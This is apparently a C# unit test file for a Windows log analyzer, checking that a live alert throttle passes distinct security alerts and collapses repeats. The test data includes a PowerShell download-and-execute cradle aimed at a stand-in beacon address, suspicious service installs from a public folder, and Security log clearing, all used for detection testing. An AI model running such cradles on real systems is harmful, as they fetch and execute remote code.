using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Network;
using LogAnalyzer.Infrastructure;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>A different action is another alert; the same one a thousand times is one.</summary>
    public class SessionReview03ThrottleTests
    {
        private const string Sys = @"C:\Windows\System32\";
        private static int Admitted(LiveAlertThrottle throttle, params ParsedEvent[] events)
        {
            var rules = new LiveSecurityMonitoringEngine();
            return events.Count(e => rules.EvaluateLiveEvent(e) is { } alert && throttle.Admit(alert, e));
        }

        [Fact]
        public void Two_different_scripts_both_get_through() => Assert.Equal(2, Admitted(new LiveAlertThrottle(),
            Script("iex((New-Object Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))"),
            Script("iex((New-Object Net.WebClient).DownloadString('http://203.0.113.9/beacon'))")));

        [Fact]
        public void Two_services_both_get_through() => Assert.Equal(2, Admitted(new LiveAlertThrottle(),
            ServiceInstalled("svc", @"C:\Users\Public\a.exe"), ServiceInstalled("svc2", @"C:\Users\Public\b.exe")));

        [Fact]
        public void Clearing_the_security_log_after_another_log_gets_through() => Assert.Equal(2, Admitted(new LiveAlertThrottle(),
            LogCleared(104, "Application"), LogCleared(1102, "Security")));

        [Fact]
        public void The_same_action_a_thousand_times_is_one_alert() => Assert.Equal(1, Admitted(new LiveAlertThrottle(),
            Enumerable.Range(0, 1000).Select(_ => ServiceInstalled("svc", @"C:\Users\Public\a.exe")).ToArray()));

        [Fact]
        public void The_number_of_open_alerts_is_bounded()
        {
            var throttle = new LiveAlertThrottle();
            var e = ServiceInstalled("svc", @"C:\Users\Public\a.exe");
            for (int i = 0; i < 3 * LiveAlertThrottle.MaxOpen; i++)
                throttle.Admit(new DetectedIssue { Title = "t" + i, Severity = "Low" }, e);
            Assert.InRange(throttle.Open, 1, LiveAlertThrottle.MaxOpen);
        }
    }
}
